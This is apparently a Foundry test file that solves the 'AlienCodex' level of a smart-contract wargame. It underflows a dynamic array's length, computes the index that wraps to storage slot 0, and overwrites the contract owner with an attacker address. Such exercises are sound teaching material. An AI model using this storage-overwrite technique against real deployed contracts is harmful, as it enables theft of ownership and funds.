//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level19_AlienCodex.sol";

contract Level19Test is Test {
    AlienCodex public victim;
    address attacker = makeAddr("attacker");

    function setUp() public {
        victim = new AlienCodex();
    }

    function test_Exploit() public {
        console.logAddress(victim.owner());
        console.logAddress(attacker);
        victim.makeContact();
        victim.retract();
        uint256 i = type(uint256).max - uint256(keccak256(abi.encode(1))) + 1;
        victim.revise(i, bytes32(uint256(uint160(attacker))));
        console.logAddress(victim.owner());

        assertEq(victim.owner(), attacker, "test failed");
    }
}
